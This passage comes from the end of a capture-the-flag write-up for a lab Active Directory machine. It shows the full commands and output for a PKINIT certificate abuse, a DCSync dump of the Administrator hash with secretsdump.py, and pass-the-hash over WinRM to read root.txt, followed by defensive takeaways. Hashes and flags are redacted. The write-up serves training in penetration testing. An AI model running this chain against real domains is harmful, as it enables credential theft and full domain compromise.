[*] Got hash for 'dc01$@darkness.htb': aad3b435b51404eeaad3b435b51404ee:<DC01_NT_HASH>
```

The certificate works for PKINIT as `DC01$`, and the KDC returns both a TGT and the NT hash of the machine account.

### DCSync as DC01$

`DC01$` is the domain controller's computer account, so it has the replication rights needed for DCSync. Using the recovered NT hash, I dumped the Administrator account.

```bash
secretsdump.py -hashes ':<DC01_NT_HASH>' -just-dc-user Administrator \
  -dc-ip 10.129.7.18 'DARKNESS/DC01$@10.129.7.18'
```

```text
[*] Dumping Domain Credentials (domain\uid:rid:lmhash:nthash)
[*] Using the DRSUAPI method to get NTDS.DIT secrets
Administrator:500:aad3b435b51404eeaad3b435b51404ee:<ADMIN_NT_HASH>:::
[*] Kerberos keys grabbed
...
```

That gave me the Administrator NT hash and Kerberos keys for the domain.

### Root

Finally, I used WinRM with pass-the-hash as Administrator and read `root.txt` from the Administrator desktop.

```bash
nxc winrm 10.129.7.18 -u Administrator -H '<ADMIN_NT_HASH>' \
  -x 'type C:\Users\Administrator\Desktop\root.txt'
```

```text
WINRM  10.129.7.18  5985  DC01  [+] DARKNESS.HTB\Administrator:<ADMIN_NT_HASH> (Pwn3d!)
WINRM  10.129.7.18  5985  DC01  [+] Executed command (shell type: cmd)
```

With pass-the-hash, `nxc winrm` used a `cmd` shell, so `type` was needed instead of PowerShell's `Get-Content`. Both `user.txt` and `root.txt` were retrieved. Since the box is still active, I am leaving the flag values out of this writeup.

## Key takeaways

- A hidden DNS record plus an IIS reverse proxy can expose internal tooling that is not reachable from the main site.
- TeamCity's `secure:` values are only obfuscated. If an attacker can read the HSQLDB data file, VCS and deploy credentials are recoverable.
- CVE-2026-54121 shows why AD CS attack surface goes beyond standard ESC checks. A CA that follows attacker-controlled `cdc` and `rmd` attributes during certificate enrollment can be tricked into issuing a certificate for a domain controller machine account.

Rooted!
